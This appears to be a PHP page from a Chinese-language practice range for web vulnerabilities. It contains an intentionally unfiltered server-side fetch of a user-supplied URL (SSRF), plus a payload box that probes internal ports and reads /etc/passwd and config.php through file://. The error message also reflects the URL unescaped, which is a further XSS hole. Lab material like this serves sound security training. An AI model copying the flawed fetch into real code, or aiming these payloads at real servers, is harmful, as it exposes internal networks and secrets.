<?php
session_start();
require_once '../config.php';

// SSRF 漏洞模块
$msg = '';
$response = '';

// ====== 漏洞：允许用户指定 URL 来获取远程资源 ======
if (isset($_GET['url'])) {
    $url = $_GET['url']; // 未做任何过滤！
    // 禁用错误输出
    $ctx = stream_context_create(['http' => ['timeout' => 5]]);
    $response = @file_get_contents($url, false, $ctx);
    if ($response === false) {
        $msg = "❌ 无法访问: $url";
        $response = '';
    } else {
        $msg = "✅ 成功获取远程内容 (" . strlen($response) . " bytes)";
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🌐 SSRF服务端请求伪造 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>🌐 SSRF服务端请求伪造</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>服务器直接从 <code>$_GET['url']</code> 获取远程内容，未做任何域名/IP过滤。</p>
        <p><strong>危害：</strong>可扫描内网、攻击内部服务、读取云元数据</p>
    </div>
    <div class="section">
        <h2>🔍 远程资源获取</h2>
        <form method="GET" style="margin:15px 0;">
            <input type="text" name="url" placeholder="http://example.com" style="padding:8px;width:350px;" value="<?= isset($_GET['url']) ? htmlspecialchars($_GET['url']) : '' ?>">
            <button type="submit">获取</button>
        </form>
        <?php if ($msg): ?>
        <div style="color:<?= strpos($msg,'✅')!==false?'#00ff88':'#ff6644' ?>;background:#0a0e17;padding:8px;border-radius:6px;margin:10px 0;">
            <?= $msg ?>
        </div>
        <?php endif; ?>
        <?php if ($response): ?>
        <div class="code-block">
            <h3>📄 响应内容</h3>
            <pre style="max-height:300px;overflow:auto;background:#0a0e17;padding:15px;border-radius:6px;font-size:12px;"><?= htmlspecialchars(substr($response, 0, 3000)) ?></pre>
        </div>
        <?php endif; ?>

        <div class="exploit-box">
            <h3>💥 EXP</h3>
            <pre># 探测内网服务：
?url=http://127.0.0.1:3306/
?url=http://127.0.0.1:8080/
?url=http://nginx/
?url=http://db:3306/

# 读取本地文件（利用file协议）：
?url=file:///etc/passwd
?url=file:///var/www/html/config.php

# 探测端口（通过响应时间/内容判断）：
?url=http://192.168.1.1:22/
?url=http://192.168.1.1:80/</pre>
        </div>
    </div>
    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
